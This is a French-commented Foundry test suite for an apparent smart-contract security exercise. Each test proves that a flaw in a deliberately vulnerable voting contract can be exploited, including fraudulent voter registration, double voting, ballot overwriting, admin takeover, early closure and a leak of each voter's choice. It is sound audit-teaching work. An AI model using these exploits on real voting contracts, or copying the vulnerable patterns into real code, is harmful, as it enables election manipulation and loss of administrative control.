// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, Vm} from "forge-std/Test.sol";
import {stdError} from "forge-std/StdError.sol";
import {DemosVote} from "../src/DemosVote_vulnerable.sol";
import {DemosVote_Attaquant} from "../src/DemosVote_Attaquant.sol";

/// @notice ÉTAPE 2 — Chaque test PROUVE qu'une faille est exploitable sur le contrat
///         d'origine. Un test vert = l'attaque a réussi.
contract DemosVoteVulnerableTest is Test {
    DemosVote vote;
    DemosVote_Attaquant attaquant;

    address admin = makeAddr("admin");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address carol = makeAddr("carol");
    address pirate = makeAddr("pirate"); // compte de l'attaquant (jamais inscrit par l'admin)

    event ResultatFinal(string gagnant, uint nombreVotes);

    function setUp() public {
        vm.prank(admin);
        vote = new DemosVote();

        string[] memory options = new string[](3);
        options[0] = "Alice";
        options[1] = "Bob";
        options[2] = "Carla";
        vm.startPrank(admin);
        vote.creerScrutin("Qui sera delegue ?", options, 24);
        vote.inscrireElecteur(alice);
        vote.inscrireElecteur(bob);
        vote.inscrireElecteur(carol);
        vm.stopPrank();

        vm.prank(pirate);
        attaquant = new DemosVote_Attaquant(address(vote));
    }

    function _estInscrit(address a) internal view returns (bool inscrit) {
        (inscrit,,) = vote.electeurs(a);
    }

    function _aVote(address a) internal view returns (bool v) {
        (, v,) = vote.electeurs(a);
    }

    function _dateFin() internal view returns (uint fin) {
        (,, fin,,) = vote.scrutin();
    }

    function _estActif() internal view returns (bool actif) {
        (,,, actif,) = vote.scrutin();
    }

    // ---------------------------------------------------------------- F1
    function test_F1_inscriptionParNimporteQui() public {
        address[] memory fantomes = new address[](3);
        fantomes[0] = makeAddr("fantome1");
        fantomes[1] = makeAddr("fantome2");
        fantomes[2] = makeAddr("fantome3");

        vm.prank(pirate);
        attaquant.attaqueF1_inscriptionFrauduleuse(fantomes);

        assertTrue(_estInscrit(address(attaquant)), "l'attaquant s'est inscrit lui-meme");
        for (uint i = 0; i < 3; i++) {
            assertTrue(_estInscrit(fantomes[i]), "fantome inscrit");
            vm.prank(fantomes[i]);
            vote.voter(1); // les fantômes votent tous "Bob"
        }
        assertEq(vote.obtenirResultat(1), 3, "3 voix frauduleuses pour Bob");
    }

    // ---------------------------------------------------------------- F2
    function test_F2_rouvrirUnVoteTermine() public {
        vm.warp(_dateFin() + 1);
        vm.prank(alice);
        vm.expectRevert(bytes("Vote ferme"));
        vote.voter(0);

        vm.prank(pirate);
        attaquant.attaqueF2_prolonger(1000); // +1000 h, sans aucun contrôle
        assertEq(_dateFin(), block.timestamp + 1000 hours);

        vm.prank(alice);
        vote.voter(0); // le vote, pourtant terminé, est de nouveau ouvert
        assertEq(vote.obtenirResultat(0), 1);
    }

    function test_F2_prolongerIndefiniment() public {
        for (uint i = 0; i < 5; i++) {
            vm.warp(_dateFin()); // juste avant la fermeture...
            vm.prank(pirate);
            attaquant.attaqueF2_prolonger(24); // ...on repousse encore
        }
        assertGt(_dateFin(), block.timestamp, "le vote ne se ferme jamais");
    }

    function test_F2_fermerLeVoteImmediatement() public {
        vm.prank(pirate);
        attaquant.attaqueF2_prolonger(0); // dateFin = maintenant
        vm.warp(block.timestamp + 1);
        vm.prank(alice);
        vm.expectRevert(bytes("Vote ferme"));
        vote.voter(0);
    }

    // ---------------------------------------------------------------- F3
    function test_F3_censureDunElecteur() public {
        vm.prank(pirate);
        attaquant.attaqueF3_desinscrireVictime(alice);
        assertFalse(_estInscrit(alice));
        vm.prank(alice);
        vm.expectRevert(bytes("Non inscrit"));
        vote.voter(0);
    }

    function test_F3_desinscriptionApresVote_voteGardeDossierEfface() public {
        vm.prank(alice);
        vote.voter(0);
        vm.prank(pirate);
        attaquant.attaqueF3_desinscrireVictime(alice);

        assertEq(vote.obtenirResultat(0), 1, "le vote reste compte");
        assertEq(vote.totalVotes(), 1);
        assertFalse(_estInscrit(alice), "mais l'electeur n'existe plus");
        assertFalse(_aVote(alice), "et rien ne dit qu'il a vote");
    }

    function test_F3_voterEffacerRevoter() public {
        vm.prank(pirate);
        attaquant.attaqueF3_voterEffacerRevoter(1, 3);
        assertEq(vote.obtenirResultat(1), 3, "une seule adresse, trois voix");
        assertEq(vote.totalVotes(), 3);
    }

    // ---------------------------------------------------------------- F4
    function test_F4_doubleVoteParReinscription() public {
        vm.prank(pirate);
        attaquant.attaqueF4_doubleVote(2, 10);
        assertEq(vote.obtenirResultat(2), 10, "une seule adresse, dix voix");
        assertEq(vote.totalVotes(), 10);
    }

    function test_F4_unElecteurHonnetePeutRevoterSiOnLeReinscrit() public {
        vm.prank(alice);
        vote.voter(0);
        vote.inscrireElecteur(alice); // n'importe qui, ou l'admin par erreur
        vm.prank(alice);
        vote.voter(0);
        assertEq(vote.obtenirResultat(0), 2);
    }

    // ---------------------------------------------------------------- F5
    function test_F5_ecraserLeScrutinEnCours() public {
        vm.prank(alice);
        vote.voter(0);

        string[] memory options = new string[](2);
        options[0] = "Oui";
        options[1] = "Non";
        vm.prank(pirate);
        attaquant.attaqueF5_ecraserScrutin("Question du pirate", options, 1000);

        assertEq(vote.obtenirQuestion(), "Question du pirate");
        (,,,, address createur) = vote.scrutin();
        assertEq(createur, address(attaquant));
        assertEq(vote.obtenirResultat(0), 0, "le vote d'Alice a disparu");
        assertEq(vote.totalVotes(), 1, "mais le total le compte encore");
        vm.prank(alice);
        vm.expectRevert(bytes("A deja vote"));
        vote.voter(0); // Alice ne peut pas voter sur la nouvelle question
    }

    // ---------------------------------------------------------------- F6
    function test_F6_reinitialisationIncomplete() public {
        vm.prank(alice);
        vote.voter(2);
        vm.prank(bob);
        vote.voter(2);
        vm.prank(carol);
        vote.voter(2);
        assertEq(vote.obtenirResultat(2), 3);

        string[] memory deux = new string[](2);
        deux[0] = "Alice";
        deux[1] = "Bob";
        vm.prank(pirate);
        attaquant.attaqueF6_effacerResultats("Qui sera delegue ?", deux);

        // Le nouveau scrutin n'a que 2 options : resultats[2] n'est pas remis à zéro
        assertEq(vote.obtenirResultat(2), 3, "compteur fantome hors de la liste");
        assertEq(vote.obtenirResultat(0) + vote.obtenirResultat(1), 0);
        assertEq(vote.totalVotes(), 3, "total incoherent avec les resultats");
        assertTrue(_aVote(alice), "les anciens votants restent bloques");
    }

    // ---------------------------------------------------------------- F7
    function test_F7_clotureAnticipeeEtRepetee() public {
        vm.prank(bob);
        vote.voter(1);

        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Bob", 1);
        vm.prank(pirate);
        attaquant.attaqueF7_cloturerMaintenant(); // 23 h avant la fin prévue

        assertFalse(_estActif());
        vm.prank(alice);
        vm.expectRevert(bytes("Le scrutin n'est pas actif"));
        vote.voter(0);

        // Deuxième clôture : un deuxième événement "ResultatFinal"
        vm.recordLogs();
        vm.prank(pirate);
        attaquant.attaqueF7_cloturerMaintenant();
        assertEq(vm.getRecordedLogs().length, 1, "resultat final emis une 2e fois");
    }

    // ---------------------------------------------------------------- F8
    function test_F8_annulationParNimporteQui() public {
        vm.prank(pirate);
        attaquant.attaqueF8_annuler();
        assertFalse(_estActif());
        vm.prank(alice);
        vm.expectRevert(bytes("Le scrutin n'est pas actif"));
        vote.voter(0);
    }

    // ---------------------------------------------------------------- F9
    function test_F9_priseDeLAdministration() public {
        vm.prank(pirate);
        attaquant.attaqueF9_prendreAdmin();
        assertEq(vote.administrateur(), address(attaquant));
    }

    function test_F9_adminEnvoyeSurAdresseNulle() public {
        vm.prank(pirate);
        vote.modifierAdministrateur(address(0));
        assertEq(vote.administrateur(), address(0), "plus personne n'est administrateur");
    }

    // ---------------------------------------------------------------- F10
    function test_F10_scrutinSansOption_clotureImpossible() public {
        vm.prank(pirate);
        attaquant.attaqueF10_scrutinVide();
        assertEq(vote.obtenirOptions().length, 0);
        assertEq(_dateFin(), block.timestamp, "duree 0 acceptee");
        vm.expectRevert(stdError.indexOOBError); // panic 0x32
        vote.cloturerScrutin();
    }

    // ---------------------------------------------------------------- F11
    function test_F11_gagnantSansAucunVote() public {
        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Alice", 0); // "Alice" gagne avec 0 voix
        vote.cloturerScrutin();
    }

    function test_F11_egaliteCachee() public {
        vm.prank(alice);
        vote.voter(1);
        vm.prank(bob);
        vote.voter(2);
        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Bob", 1); // égalité Bob/Carla : Bob déclaré seul gagnant
        vote.cloturerScrutin();
    }

    // ---------------------------------------------------------------- F12
    function test_F12_choixLisibleParTous() public {
        vm.prank(alice);
        vote.voter(2);
        (,, uint voteChoisi) = vote.electeurs(alice); // lecture publique, par n'importe qui
        assertEq(voteChoisi, 2, "on sait qu'Alice a vote Carla");
    }

    // ---------------------------------------------------------------- F13
    function test_F13_actionsSensiblesSansEvenement() public {
        vm.recordLogs();
        vote.desinscrireElecteur(alice);
        vote.prolongerVote(48);
        vote.annulerScrutin();
        vote.modifierAdministrateur(pirate);
        assertEq(vm.getRecordedLogs().length, 0, "aucune trace de ces 4 actions");
    }

    // ---------------------------------------------------------------- Démo
    function test_attaqueCombinee() public {
        vm.prank(alice);
        vote.voter(0);
        vm.prank(pirate);
        attaquant.attaqueCombinee(2);
        assertEq(vote.administrateur(), address(attaquant));
        assertEq(vote.obtenirResultat(2), 5);
        assertFalse(_estActif(), "vote clos par l'attaquant");
    }
}
